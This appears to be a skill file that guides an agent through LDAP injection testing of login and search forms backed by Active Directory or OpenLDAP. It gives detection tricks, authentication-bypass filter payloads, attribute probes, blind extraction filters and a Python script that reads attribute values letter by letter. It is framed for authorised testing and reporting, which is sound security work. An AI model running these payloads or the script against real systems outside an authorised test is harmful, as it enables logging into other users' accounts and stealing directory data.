---
name: ldap-injection
description: "LDAP injection testing. Use when a login or a search asks a directory (Active Directory, OpenLDAP): staff lookup, single sign-on, filters like (uid=*)."
metadata:
  user-invocable: "true"
---

# LDAP Injection

## Shortcut
On login/search backed by LDAP, inject filter metacharacters (`*`, `)`, `(`, `&`, `|`). First try a right user name with an EMPTY password (no injection needed), then `*` and the breakouts. For data, use `*)(attr=*` to confirm attributes, then boolean-blind extract passwords/attributes char-by-char with `password=X*`.

## Detection
- A right user name and an EMPTY password, and once without the field: LDAP treats that as an anonymous login and servers may answer "success" (RFC 4513, 5.1.2). An app that only looks for "no error" lets you in.
- Submit `*` in username and password: a successful login or changed response suggests injectable filter.
- One lone `)` gives an error and `\29` (the same sign, escaped) doesn't: the filter is built from your text.

## Payloads
Auth bypass / breakout:
```
*                              # wildcard user/pass
*)(uid=*))(|(uid=*             # username field
admin)(!(&(1=0                 # username; pass = q))
```
Attribute probes:
```
*)(userPassword=*       *)(cn=*       *)(mail=*       *)(objectClass=*
```
Blind extraction (wildcard suffix, extend on OK):
```
(&(sn=admin)(password=*))      -> OK (has password)
(&(sn=admin)(password=M*))     -> OK (starts with M)
(&(sn=admin)(password=MY*))    -> OK ...
```
userPassword byte-compare via ordering rule:
```
userPassword:2.5.13.18:=\xx          # one byte at a time
```

## Bypasses
- Both fields injectable -> use one for the wildcard and the other to close/open parens so the filter stays valid.
- Active Directory never gives out passwords (`unicodePwd` can't be read). Look at `description`, `info`, `mail`, `memberOf`: `*)(description=*pass*`.
- Most attributes ignore upper and lower case: the script gives you one of both.

## Escalation & Impact
- Login without the password -> another user's account. Blind reading -> attributes of any user.

## Payload script (blind)
```python
import requests, string
alpha = string.ascii_lowercase + string.digits + "-_.@ "
flag = ""
while True:
    for c in alpha:
        r = requests.get("http://t/", params={"search": f"YOURUSER)(description={flag}{c}*"})
        if "TRUE" in r.text: flag += c; print(flag); break
    else: break
```

## Proof
- Logged in as your second test account without its password, or one attribute of that account read letter by letter.

## Do not report
- "Invalid" for `*`, or `*` in a search that is meant to take it. Compare a true with a false filter: `*)(objectClass=*` against `*)(objectClass=zz9`.
- A 500 after `)` with nothing more.

## Tools
- The script above, or Burp Intruder. With a login of your own for the directory: ldapsearch.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection
- https://owasp.org/www-community/attacks/LDAP_Injection
